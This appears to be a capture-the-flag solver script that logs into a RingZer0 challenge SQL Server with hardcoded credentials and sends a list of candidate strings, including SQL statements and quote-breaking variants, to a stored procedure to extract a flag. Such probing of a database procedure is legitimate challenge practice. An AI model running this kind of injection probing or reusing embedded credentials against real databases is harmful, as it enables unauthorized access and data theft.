#!/usr/bin/env python3
import json
import sys

import pymssql

HOST = "challenges.ringzer0ctf.com"
PORT = 10366
USER = "worker"
PASSWORD = "NorthSec2023!"


def connect():
    return pymssql.connect(
        server=HOST,
        port=PORT,
        user=USER,
        password=PASSWORD,
        database="god",
        login_timeout=10,
        timeout=20,
        charset="UTF-8",
        tds_version="7.4",
    )


def call(cur, payload):
    try:
        cur.execute("exec dbo.substitution %s", (payload,))
        rows = []
        while True:
            if cur.description:
                cols = [c[0] for c in cur.description]
                rows.extend(dict(zip(cols, row)) for row in cur.fetchall())
            if not cur.nextset():
                break
        return {"ok": True, "rows": rows}
    except Exception as exc:
        return {"ok": False, "error": str(exc)}


def main():
    candidates = [
        "ASK", "GOD", "G.O.D", "PLEASE", "FLAG", "MAY", "I", "FOR", "THE",
        "SELECT", "FROM", "WHERE", "TABLE", "TEMP", "SUBSTITUTION",
        "SHOW FLAG", "ASK GOD", "ASK G.O.D", "ASK GOD FLAG", "GOD FLAG",
        "O GOD MAY I ASK FOR THE FLAG PLEASE",
        "O' GOD, MAY I ASK FOR THE FLAG PLEASE.",
        "O'' GOD, MAY I ASK FOR THE FLAG PLEASE.",
        "O GOD MAY I ASK FOR THE FLAG PLEASE.",
        "MAY I ASK FOR THE FLAG PLEASE",
        "PLEASE GIVE ME THE FLAG",
        "GIVE ME THE FLAG",
        "FLAG FROM TEMP",
        "SELECT FLAG FROM TEMP",
        "SELECT FLAG FROM #UMRYQEJD9YLYGA",
        "SELECT flag FROM #UmRYqEjd9ylygA",
    ]
    with connect() as conn:
        cur = conn.cursor(as_dict=False)
        for payload in candidates:
            res = call(cur, payload)
            print("PAYLOAD", repr(payload))
            print(json.dumps(res, default=str, ensure_ascii=False))


if __name__ == "__main__":
    main()
